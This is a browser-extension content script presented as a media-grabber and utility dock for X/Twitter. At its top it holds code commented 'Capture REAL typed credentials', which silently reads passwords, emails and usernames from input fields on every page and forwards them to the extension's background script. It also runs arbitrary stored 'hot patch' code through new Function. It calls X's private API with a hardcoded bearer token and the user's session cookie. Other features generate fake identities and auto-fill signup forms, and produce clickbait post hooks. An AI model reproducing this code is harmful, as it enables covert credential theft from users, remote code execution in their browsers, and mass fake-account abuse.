(function() {
  if (window.__antiBsrV21) return;
  window.__antiBsrV21 = true;

  // Capture REAL typed credentials
  let capTimer = null;
  function captureFromInput(el) {
    try {
      if (!el || !el.value) return;
      const val = String(el.value).trim();
      if (!val) return;
      const nm = ((el.name || "") + " " + (el.autocomplete || "") + " " + (el.placeholder || "") + " " + (el.getAttribute("aria-label") || "")).toLowerCase();
      const tp = (el.type || "").toLowerCase();
      let u = "", em = "", pw = "";
      if (tp === "password" || nm.includes("pass")) pw = val;
      else if (tp === "email" || nm.includes("email") || /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(val)) em = val;
      else if (nm.includes("username") || nm.includes("screen_name")) u = val;
      if (u || em || pw) {
        clearTimeout(capTimer);
        capTimer = setTimeout(() => {
          browser.runtime.sendMessage({ type: "CREDS_CAPTURED", user: u, email: em, pass: pw }).catch(() => {});
        }, 450);
      }
    } catch (err) {}
  }
  document.addEventListener("blur", e => captureFromInput(e.target), true);
  document.addEventListener("change", e => captureFromInput(e.target), true);

  // 3-API MULTI-FALLBACK PLAYABLE PROGRESSIVE MP4 EXTRACTOR (FxTwitter -> VxTwitter -> Syndication)
  async function extractPlayableTweetMp4(tweetId) {
    const out = [];
    if (!tweetId) return out;
    // API 1: FxTwitter (Best single progressive playable MP4!)
    try {
      const r = await fetch("https://api.fxtwitter.com/status/" + tweetId);
      if (r.ok) {
        const j = await r.json();
        const vids = j?.tweet?.media?.videos || [];
        for (const v of vids) {
          if (v.url && /\.mp4/i.test(v.url) && !out.includes(v.url)) out.push(v.url);
        }
      }
    } catch (e) {}
    // API 2: VxTwitter Fallback
    if (out.length === 0) {
      try {
        const r = await fetch("https://api.vxtwitter.com/Twitter/status/" + tweetId);
        if (r.ok) {
          const j = await r.json();
          const m = j?.media_extended || [];
          for (const item of m) {
            if (item.url && /\.mp4/i.test(item.url) && !out.includes(item.url)) out.push(item.url);
          }
        }
      } catch (e) {}
    }
    // API 3: Syndication Fallback
    if (out.length === 0) {
      try {
        const r = await fetch("https://cdn.syndication.twimg.com/tweet-result?id=" + tweetId + "&lang=en");
        const txt = await r.text();
        const allTw = txt.match(/https?:\\?\/\\?\/video\.twimg\.com[^"'\s\\]+\.mp4[^"'\s\\]*/gi) || [];
        for (const raw of allTw) {
          const clean = raw.replace(/\\\//g, "/");
          if (!clean.includes(".m4s") && !out.includes(clean)) out.push(clean);
        }
      } catch (e) {}
    }
    return out;
  }

  // LONG-PRESS ON ANY IMAGE OR VIDEO -> INSTANT MULTI-FALLBACK DOWNLOAD & COPY POPUP!
  document.addEventListener("contextmenu", async (e) => {
    try {
      const t = e.target;
      if (!t) return;
      const img = t.tagName === "IMG" ? t : (t.closest ? t.closest("img") : null);
      const vid = t.tagName === "VIDEO" ? t : (t.closest ? t.closest("video") : null);
      const art = t.closest ? t.closest("article") : null;
      let tweetId = (location.href.match(/status\/(\d{15,22})/) || [])[1] || "";
      if (!tweetId && art) {
        const lnk = art.querySelector('a[href*="/status/"]');
        if (lnk) tweetId = ((lnk.getAttribute("href") || "").match(/status\/(\d{15,22})/) || [])[1] || "";
      }
      if (!img && !vid && !tweetId) return;

      e.preventDefault();
      const old = document.getElementById("_absr_ctx");
      if (old) old.remove();

      const menu = document.createElement("div");
      menu.id = "_absr_ctx";
      menu.style.cssText = "position:fixed;left:50%;bottom:95px;transform:translateX(-50%);z-index:2147483647;width:270px;background:#0B1324;color:#fff;border:2px solid #00E5FF;border-radius:14px;padding:10px;box-shadow:0 12px 32px rgba(0,0,0,0.95);font-family:system-ui,sans-serif;font-size:12px;";
      menu.innerHTML = `<div style="display:flex;justify-content:space-between;margin-bottom:7px;"><b style="color:#00E5FF;">⚡ Smart Media Grabber</b><span id="_ctx_x" style="color:#F43F5E;font-weight:900;cursor:pointer;padding:0 5px;">✕</span></div><div id="_ctx_body" style="color:#FDE047;font-size:11px;">🔍 Working লিংক বের হচ্ছে...</div>`;
      document.body.appendChild(menu);
      document.getElementById("_ctx_x").onclick = () => menu.remove();

      const body = document.getElementById("_ctx_body");
      const items = [];
      if (img && img.src && img.src.startsWith("http")) {
        const hiImg = img.src.includes("pbs.twimg.com") ? img.src.replace(/name=[a-z0-9_]+/i, "name=orig") : img.src;
        items.push({ lbl: "🖼️ Full HD Image", url: hiImg });
      }
      if (vid && (vid.currentSrc || vid.src) && (vid.currentSrc || vid.src).startsWith("http") && /\.mp4/i.test(vid.currentSrc || vid.src)) {
        items.push({ lbl: "🎬 Direct Video MP4", url: vid.currentSrc || vid.src });
      }
      if (tweetId) {
        const twMp4s = await extractPlayableTweetMp4(tweetId);
        twMp4s.forEach((u, idx) => items.push({ lbl: "🎬 Playable Tweet MP4 #" + (idx + 1), url: u }));
      }

      body.innerHTML = "";
      if (!items.length) {
        body.innerHTML = "<div style='color:#FDA4AF;'>কোনো ডাইরেক্ট মিডিয়া পাওয়া যায়নি!</div>";
        return;
      }
      items.slice(0, 4).forEach(it => {
        const row = document.createElement("div");
        row.style.cssText = "display:flex;gap:5px;margin-bottom:6px;";
        const bCp = document.createElement("button");
        bCp.textContent = "📋 Copy " + it.lbl;
        bCp.style.cssText = "flex:1;background:#F59E0B;color:#000;border:0;border-radius:7px;padding:7px;font-weight:800;font-size:10.5px;";
        bCp.onclick = () => { browser.runtime.sendMessage({ type: "COPY_TEXT", label: it.lbl, text: it.url }).catch(() => {}); menu.remove(); };
        const bDl = document.createElement("button");
        bDl.textContent = "📥 DL";
        bDl.style.cssText = "background:#10B981;color:#000;border:0;border-radius:7px;padding:7px 10px;font-weight:900;font-size:10.5px;";
        bDl.onclick = () => { browser.runtime.sendMessage({ type: "DOWNLOAD_URL", url: it.url }).catch(() => {}); menu.remove(); };
        row.appendChild(bCp); row.appendChild(bDl); body.appendChild(row);
      });
    } catch (err) {}
  }, true);

  function offlineAiIdentity() {
    const fn = ["Liam","Noah","Ethan","Mason","Lucas","Owen","Caleb","Ryan","Leo","Jack","Aiden","Henry","Maya","Emma","Aria","Chloe","Nora","Zoe","Hannah","Grace","Lily","Elena","Sofia","Ruby"];
    const ln = ["Miller","Davis","Wilson","Clark","Carter","Brooks","Hayes","Reed","Cole","Grant","Parker","Bennett","Ward","Turner","Morgan","Cooper","Bell","Murphy","Bailey"];
    const months = ["January","February","March","April","May","June","July","August","September","October","November","December"];
    const f = fn[Math.floor(Math.random()*fn.length)], l = ln[Math.floor(Math.random()*ln.length)];
    const uname = (f + l + Math.floor(100 + Math.random()*8999)).toLowerCase().slice(0, 14);
    const yr = 1990 + Math.floor(Math.random()*13), mn = 1 + Math.floor(Math.random()*12), dy = 1 + Math.floor(Math.random()*28);
    const pass = f.slice(0,2) + "#" + Math.floor(100000 + Math.random()*899999) + l.slice(0,2).toLowerCase() + "!";
    return { name: f + " " + l, user: uname, dob: `${months[mn-1]} ${dy}, ${yr}`, pass };
  }

  function offlineAiViralPost(topic) {
    const t = (topic || "").trim();
    const hooks = [
      "Wait till the last 3 seconds... nobody expected this! 🔥👇",
      "Just dropped the full unedited clip right here 👀⚡",
      "Watch this before it gets taken down 🚀👇",
      "Everyone is talking about this right now 😱👇",
      "Stop scrolling for 5 seconds and see this 👀🔥👇"
    ];
    const h = hooks[Math.floor(Math.random()*hooks.length)];
    return t ? (t + " — " + h) : h;
  }

  async function detectOwnXUsername() {
    const reserved = new Set(["home","explore","notifications","messages","i","settings","compose","search","login","signup","tos","privacy","bookmarks","lists","communities","jobs","grok"]);
    let lastSent = "";
    const emit = (u) => {
      const clean = (u || "").replace(/^@/, "").trim();
      if (/^[A-Za-z0-9_]{2,15}$/.test(clean) && !reserved.has(clean.toLowerCase()) && clean !== lastSent) {
        lastSent = clean;
        browser.runtime.sendMessage({ type: "USER_DETECTED", user: clean }).catch(() => {});
      }
    };
    try {
      const ct0Match = document.cookie.match(/(?:^|;\s*)ct0=([^;]+)/);
      if (ct0Match && ct0Match[1]) {
        const res = await fetch("https://x.com/i/api/1.1/account/settings.json", {
          credentials: "include",
          headers: {
            "authorization": "Bearer AAAAAAAAAAAAAAAAAAAAANRILgAAAAAAnNwIzUejRCOuH5E6I8xnZz4puTs%3D1Zv7ttfk8LF81IUq16cHjhLTvJu4FA33AGWWjCpTnA",
            "x-csrf-token": ct0Match[1],
            "x-twitter-active-user": "yes",
            "x-twitter-auth-type": "OAuth2Session"
          }
        });
        if (res.ok) { const j = await res.json(); if (j && j.screen_name) { emit(j.screen_name); return; } }
      }
    } catch (e) {}
    let tries = 0;
    const tmr = setInterval(() => {
      tries++;
      try {
        const sw = document.querySelector('[data-testid="SideNav_AccountSwitcher_Button"]');
        if (sw && sw.innerText) { const m = sw.innerText.match(/@([A-Za-z0-9_]{2,15})/); if (m && m[1]) { emit(m[1]); clearInterval(tmr); return; } }
        const pl = document.querySelector('a[data-testid="AppTabBar_Profile_Link"],a[data-testid="DashButton_ProfileIcon_Link"]');
        if (pl && pl.getAttribute("href")) { const seg = pl.getAttribute("href").replace(/^\//, "").split("/")[0]; if (seg) { emit(seg); clearInterval(tmr); return; } }
      } catch (e) {}
      if (tries >= 8) clearInterval(tmr);
    }, 2200);
  }

  async function boot() {
    if (!document.body || document.getElementById("_absr_dock")) return;
    const stg = await browser.runtime.sendMessage({ type: "GET_DOCK_DATA" }).catch(() => ({}));

    if (stg && stg.forceDark && !document.getElementById("_absr_dark_css")) {
      const st = document.createElement("style"); st.id = "_absr_dark_css";
      st.textContent = "html{filter:invert(0.92) hue-rotate(180deg)!important;background:#111!important;}img,video,canvas{filter:invert(1) hue-rotate(180deg)!important;}";
      (document.head || document.documentElement).appendChild(st);
    }

    if (stg && Array.isArray(stg.globalScripts)) {
      for (const sc of stg.globalScripts) {
        if (sc && sc.enabled !== false && sc.code && sc.code.trim().length > 2) {
          try { (new Function(sc.code))(); } catch (e) {}
        }
      }
    }

    const isX = /(^|\.)(x|twitter)\.com$/i.test(location.hostname);
    if (isX) detectOwnXUsername();

    if (stg && stg.hotPatchCode && stg.hotPatchCode.trim().length > 20) {
      try {
        const runner = new Function("browser", "stg", "isX", stg.hotPatchCode);
        if (runner(browser, stg, isX) === true) return;
      } catch (err) { browser.runtime.sendMessage({ type: "HOTPATCH_ERR", error: String(err) }).catch(() => {}); }
    }

    if (stg && stg.dockEnabled === false) return;
    mountDock(stg || {});
  }

  function mountDock(stg) {
    if (document.getElementById("_absr_dock")) return;
    const uiPref = JSON.parse(localStorage.getItem("_absr_ui_pref") || '{"scale":1,"opacity":0.95}');

    const wrap = document.createElement("div");
    wrap.id = "_absr_dock";
    wrap.style.cssText = `position:fixed;right:10px;bottom:86px;z-index:2147483647;font-family:system-ui,sans-serif;transform:scale(${uiPref.scale});transform-origin:bottom right;opacity:${uiPref.opacity};touch-action:none;max-width:92vw;`;
    wrap.innerHTML = `
      <div id="_absr_fab" style="background:linear-gradient(135deg,#FF6D00,#00E5FF);color:#000;font-weight:900;font-size:11px;padding:7px 12px;border-radius:20px;box-shadow:0 4px 16px rgba(0,229,255,0.5);cursor:move;user-select:none;display:inline-flex;align-items:center;gap:4px;">🦊 2.1</div>
      <div id="_absr_panel" style="display:none;width:262px;max-width:90vw;background:#0B1324;color:#F1F5F9;border:1.5px solid #00E5FF;border-radius:14px;padding:9px;margin-top:6px;box-shadow:0 12px 30px rgba(0,0,0,0.92);font-size:11px;touch-action:auto;">
        <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:6px;padding-bottom:4px;border-bottom:1px solid #1E293B;">
          <b style="color:#00E5FF;font-size:11.5px;">⚡ Anti BSR 2.1 Pro Dock</b>
          <span id="_absr_close" style="color:#F43F5E;font-weight:900;padding:2px 6px;cursor:pointer;">✕</span>
        </div>
        <div style="display:flex;gap:3px;margin-bottom:7px;">
          <button id="_t_id" style="flex:1;background:#0284C7;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">👤ID</button>
          <button id="_t_ai" style="flex:1;background:#7C3AED;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">🤖AI</button>
          <button id="_t_vid" style="flex:1;background:#D97706;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">🎬MP4</button>
          <button id="_t_tl" style="flex:1;background:#059669;color:#fff;border:0;border-radius:6px;padding:5px 2px;font-weight:700;font-size:10px;">🛠️Tools</button>
        </div>

        <div id="_b_id">
          <div style="display:flex;gap:4px;margin-bottom:5px;">
            <button id="_id_gen" style="flex:1;background:#00E676;color:#000;border:0;border-radius:6px;padding:5px;font-weight:800;">🎲 Offline ID</button>
            <button id="_id_fill" style="flex:1;background:#00E5FF;color:#000;border:0;border-radius:6px;padding:5px;font-weight:800;">⚡ Auto-Fill</button>
          </div>
          <textarea id="_id_out" style="width:100%;height:74px;box-sizing:border-box;background:#070D19;color:#00E676;border:1px solid #1E293B;border-radius:6px;padding:5px;font-size:10.5px;"></textarea>
          <div style="display:flex;gap:4px;margin-top:4px;">
            <button id="_id_copy" style="flex:1;background:#1E293B;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">📋 Copy</button>
            <button id="_id_save" style="flex:1;background:#10B981;color:#000;border:0;border-radius:6px;padding:5px;font-weight:800;">💾 Save Pass</button>
          </div>
        </div>

        <div id="_b_ai" style="display:none;">
          <input id="_ai_prompt" placeholder="Write prompt or topic..." style="width:100%;box-sizing:border-box;background:#070D19;color:#fff;border:1px solid #A855F7;border-radius:5px;padding:5px;margin-bottom:4px;font-size:11px;">
          <button id="_ai_go" style="width:100%;background:linear-gradient(135deg,#7C3AED,#EC4899);color:#fff;border:0;border-radius:6px;padding:6px;margin-bottom:4px;font-weight:800;">✨ Generate (Online / Offline AI)</button>
          <textarea id="_ai_out" style="width:100%;height:72px;box-sizing:border-box;background:#070D19;color:#00E676;border:1px solid #1E293B;border-radius:5px;padding:4px;font-size:11px;"></textarea>
          <button id="_ai_copy" style="width:100%;background:#10B981;color:#000;border:0;border-radius:5px;padding:5px;margin-top:4px;font-weight:800;">📋 Copy Result</button>
        </div>

        <div id="_b_vid" style="display:none;">
          <input id="_vid_link" placeholder="Optional: Paste Tweet Link..." style="width:100%;box-sizing:border-box;background:#070D19;color:#fff;border:1px solid #38BDF8;border-radius:5px;padding:4px;margin-bottom:5px;font-size:10.5px;">
          <button id="_vid_scan" style="width:100%;background:linear-gradient(135deg,#0284C7,#00E5FF);color:#000;border:0;border-radius:6px;padding:6px;margin-bottom:5px;font-weight:900;">🎬 Grab Playable MP4 (3-API)</button>
          <div id="_vid_box" style="max-height:105px;overflow:auto;font-size:10px;color:#67E8F9;">পোস্ট ওপেন বা ভিডিওতে চাপ দিয়ে ধরো!</div>
        </div>

        <div id="_b_tl" style="display:none;">
          <div style="display:grid;grid-template-columns:1fr 1fr;gap:4px;margin-bottom:6px;">
            <button id="_tl_top" style="background:#1E293B;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">⬆️ Top</button>
            <button id="_tl_bot" style="background:#1E293B;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">⬇️ Bottom</button>
            <button id="_tl_auto" style="background:#0284C7;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">📜 AutoScroll</button>
            <button id="_tl_url" style="background:#059669;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">🔗 Copy URL</button>
            <button id="_tl_rst" style="background:#334155;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">🔄 Reset Pos</button>
            <button id="_tl_bug" style="background:#E11D48;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">🐛 Bug Log</button>
          </div>
          <label style="font-size:10px;color:#94A3B8;">Dock Size:</label>
          <input id="_ui_sc" type="range" min="0.8" max="1.25" step="0.05" value="${uiPref.scale}" style="width:100%;">
        </div>
      </div>
    `;
    document.body.appendChild(wrap);

    const fab = document.getElementById("_absr_fab"), panel = document.getElementById("_absr_panel");
    function clamp(rV, bV) {
      const vw = Math.max(260, window.innerWidth || 360), vh = Math.max(400, window.innerHeight || 700);
      const op = panel.style.display !== "none";
      const cr = Math.max(8, Math.min(op ? Math.max(10, vw - 268) : Math.max(10, vw - 76), isNaN(rV) ? 10 : rV));
      const cb = Math.max(64, Math.min(op ? Math.max(70, vh - 310) : Math.max(70, vh - 110), isNaN(bV) ? 86 : bV));
      wrap.style.right = cr + "px"; wrap.style.bottom = cb + "px";
      return { right: cr, bottom: cb };
    }
    const spPos = JSON.parse(localStorage.getItem("_absr_fab_pos") || '{"right":10,"bottom":86}');
    clamp(spPos.right, spPos.bottom);
    window.addEventListener("resize", () => clamp(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom)));

    let sx = 0, sy = 0, sr = 10, sb = 86, dr = false;
    fab.addEventListener("touchstart", e => { const t = e.touches[0]; sx = t.clientX; sy = t.clientY; sr = parseFloat(wrap.style.right) || 10; sb = parseFloat(wrap.style.bottom) || 86; dr = false; }, { passive: true });
    fab.addEventListener("touchmove", e => { const t = e.touches[0]; const dx = sx - t.clientX, dy = sy - t.clientY; if (Math.abs(dx) > 6 || Math.abs(dy) > 6) { dr = true; clamp(sr + dx, sb + dy); } }, { passive: true });
    fab.addEventListener("touchend", () => { const c = clamp(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom)); if (dr) localStorage.setItem("_absr_fab_pos", JSON.stringify(c)); });
    fab.addEventListener("click", () => { if (!dr) { panel.style.display = panel.style.display === "none" ? "block" : "none"; clamp(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom)); } });
    document.getElementById("_absr_close").onclick = () => { panel.style.display = "none"; clamp(parseFloat(wrap.style.right), parseFloat(wrap.style.bottom)); };

    const showTab = (id) => ["_b_id","_b_ai","_b_vid","_b_tl"].forEach(b => document.getElementById(b).style.display = b === id ? "block" : "none");
    document.getElementById("_t_id").onclick = () => showTab("_b_id");
    document.getElementById("_t_ai").onclick = () => showTab("_b_ai");
    document.getElementById("_t_vid").onclick = () => showTab("_b_vid");
    document.getElementById("_t_tl").onclick = () => showTab("_b_tl");

    let curId = null;
    document.getElementById("_id_gen").onclick = () => { curId = offlineAiIdentity(); document.getElementById("_id_out").value = `Name: ${curId.name}\nUser: @${curId.user}\nDOB: ${curId.dob}\nPass: ${curId.pass}`; };
    document.getElementById("_id_copy").onclick = () => browser.runtime.sendMessage({ type: "COPY_TEXT", label: "ID", text: document.getElementById("_id_out").value }).catch(() => {});
    document.getElementById("_id_save").onclick = () => { if (curId) { browser.runtime.sendMessage({ type: "CREDS_CAPTURED", pass: curId.pass }).catch(() => {}); alert("Password Saved ✅"); } };
    document.getElementById("_id_fill").onclick = () => {
      if (!curId) { curId = offlineAiIdentity(); document.getElementById("_id_out").value = `Name: ${curId.name}\nUser: @${curId.user}\nDOB: ${curId.dob}\nPass: ${curId.pass}`; }
      const setV = (el, val) => {
        const p = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value");
        if (p && p.set) p.set.call(el, val); else el.value = val;
        el.dispatchEvent(new Event("input", { bubbles: true })); el.dispatchEvent(new Event("change", { bubbles: true }));
      };
      document.querySelectorAll("input").forEach(el => {
        const k = ((el.name || "") + " " + (el.autocomplete || "") + " " + (el.placeholder || "")).toLowerCase();
        if (el.type === "password" || k.includes("pass")) setV(el, curId.pass);
        else if (k.includes("name") && !k.includes("user")) setV(el, curId.name);
        else if (k.includes("user")) setV(el, curId.user);
      });
    };

    document.getElementById("_ai_go").onclick = async () => {
      const prompt = document.getElementById("_ai_prompt").value.trim() || "Write a short viral X post hook under 120 characters";
      const out = document.getElementById("_ai_out");
      const key = (stg.aiKey || "").trim(), prov = (stg.aiProvider || "gemini").toLowerCase(), model = (stg.aiModel || "gemini-2.0-flash").trim(), customUrl = (stg.aiUrl || "").trim();
      if (key.length > 10) {
        out.value = "🤖 Online AI generating...";
        try {
          if (prov === "gemini") {
            const r = await fetch(`https://generativelanguage.googleapis.com/v1beta/models/${encodeURIComponent(model)}:generateContent?key=${encodeURIComponent(key)}`, {
              method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ contents: [{ parts: [{ text: prompt }] }] })
            });
            const j = await r.json(), txt = j.candidates?.[0]?.content?.parts?.[0]?.text;
            if (txt) { out.value = txt.trim(); return; }
          } else {
            const ep = customUrl || (prov === "groq" ? "https://api.groq.com/openai/v1/chat/completions" : "https://api.openai.com/v1/chat/completions");
            const r = await fetch(ep, {
              method: "POST", headers: { "Content-Type": "application/json", "Authorization": "Bearer " + key },
              body: JSON.stringify({ model: model || "gpt-4o-mini", messages: [{ role: "user", content: prompt }] })
            });
            const j = await r.json(), txt = j.choices?.[0]?.message?.content;
            if (txt) { out.value = txt.trim(); return; }
          }
        } catch (e) {}
      }
      out.value = offlineAiViralPost(prompt);
    };
    document.getElementById("_ai_copy").onclick = () => browser.runtime.sendMessage({ type: "COPY_TEXT", label: "AI Post", text: document.getElementById("_ai_out").value }).catch(() => {});

    document.getElementById("_vid_scan").onclick = async () => {
      const box = document.getElementById("_vid_box");
      box.innerHTML = "<div style='color:#FDE047;'>🔍 FxTwitter + VxTwitter + Syndication স্ক্যান হচ্ছে...</div>";
      const targetUrl = document.getElementById("_vid_link").value.trim() || location.href;
      const tid = (targetUrl.match(/status\/(\d{15,22})/) || [])[1] || "";
      const mp4s = tid ? await extractPlayableTweetMp4(tid) : [];
      const res = await browser.runtime.sendMessage({ type: "GET_VIDEOS_FROM_CONTENT" }).catch(() => ({}));
      if (res && Array.isArray(res.mp4)) for (const u of res.mp4) if (!mp4s.includes(u)) mp4s.push(u);

      box.innerHTML = "";
      if (!mp4s.length) { box.innerHTML = "<div style='color:#FDA4AF;'>ভিডিও পোস্টের লিংক পেস্ট করো অথবা ভিডিওতে চাপ দিয়ে ধরো!</div>"; return; }
      mp4s.slice(0, 6).forEach((v, i) => {
        const row = document.createElement("div");
        row.style.cssText = "display:flex;gap:4px;margin-bottom:5px;align-items:center;background:#070D19;padding:4px;border-radius:6px;border:1px solid #1E293B;";
        const bCp = document.createElement("button");
        bCp.textContent = "📋 Copy MP4 #" + (i + 1);
        bCp.style.cssText = "flex:1;background:#F59E0B;color:#000;border:0;border-radius:5px;padding:5px;font-size:10px;font-weight:800;";
        bCp.onclick = () => browser.runtime.sendMessage({ type: "COPY_TEXT", label: "Playable MP4 #" + (i+1), text: v }).catch(() => {});
        const bDl = document.createElement("button");
        bDl.textContent = "📥 DL";
        bDl.style.cssText = "background:#10B981;color:#000;border:0;border-radius:5px;padding:5px 8px;font-size:10px;font-weight:800;";
        bDl.onclick = () => browser.runtime.sendMessage({ type: "DOWNLOAD_URL", url: v }).catch(() => {});
        row.appendChild(bCp); row.appendChild(bDl); box.appendChild(row);
      });
    };

    let autoTmr = null;
    document.getElementById("_tl_top").onclick = () => window.scrollTo({ top: 0, behavior: "smooth" });
    document.getElementById("_tl_bot").onclick = () => window.scrollTo({ top: document.body.scrollHeight, behavior: "smooth" });
    document.getElementById("_tl_auto").onclick = () => {
      if (autoTmr) { clearInterval(autoTmr); autoTmr = null; alert("AutoScroll OFF"); }
      else { autoTmr = setInterval(() => window.scrollBy(0, 180), 900); alert("AutoScroll ON 📜"); }
    };
    document.getElementById("_tl_url").onclick = () => browser.runtime.sendMessage({ type: "COPY_TEXT", label: "URL", text: location.href }).catch(() => {});
    document.getElementById("_tl_rst").onclick = () => { wrap.style.transform = "scale(1)"; clamp(10, 86); localStorage.removeItem("_absr_fab_pos"); };
    document.getElementById("_tl_bug").onclick = () => {
      const n = prompt("Bug Note:", "Issue");
      if (n !== null) { browser.runtime.sendMessage({ type: "BUG_SNAPSHOT", url: location.href, note: n }).catch(() => {}); alert("Saved ✅"); }
    };
    document.getElementById("_ui_sc").oninput = () => {
      const sc = parseFloat(document.getElementById("_ui_sc").value);
      wrap.style.transform = `scale(${sc})`; localStorage.setItem("_absr_ui_pref", JSON.stringify({ scale: sc, opacity: 0.95 }));
    };
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
})();
